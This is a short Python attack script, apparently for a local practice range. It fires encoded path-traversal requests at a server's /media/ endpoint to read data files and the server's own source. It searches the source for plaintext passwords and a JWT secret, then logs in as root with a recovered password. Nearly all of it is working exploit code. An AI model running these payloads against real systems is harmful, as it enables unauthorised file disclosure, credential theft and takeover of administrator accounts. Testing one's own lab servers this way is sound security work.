# -*- coding: utf-8 -*-
import requests

BASE = "http://127.0.0.1:8890"
def g(p):
    r = requests.get(BASE + p, timeout=8)
    return r.status_code, r.text

# 1) relative traversal variants (deep enough to reach project data dir)
tests = [
    "/media/..%2f..%2f..%2f..%2fdata%2frange_level.txt",
    "/media/..%5c..%5c..%5c..%5cdata%5crange_level.txt",
    "/media/..%2f..%2f..%2f..%2fdata%2frange_flags.log",
    "/media/..%2f..%2f..%2f..%2fdata%2frange_tamper.log",
]
for t in tests:
    sc, b = g(t)
    print("[%d] %s -> %s" % (sc, t, b[:200].replace("\n", " ")))

# 2) absolute path read of source, check whether USERS plaintext passwords are exposed
sc, b = g("/media/D:%5CArtex%5Ctools%5Crange%5Crange_server.py")
print("\n[%d] source read len=%d" % (sc, len(b)))
for needle in ["alice123", "bob123", "S3cr3t-R00t!2026", "USERS", "JWT_SECRET"]:
    print("  contains %-20s : %s" % (needle, needle in b))
print("  tail:", b[-200:].replace("\n", " "))

# 3) login with the recovered root password (read-only proof that creds are real)
import json
r = requests.post(BASE + "/api/login", json={"username": "root", "password": "S3cr3t-R00t!2026"}, timeout=8)
print("\n[root login] %d %s" % (r.status_code, r.text[:200]))
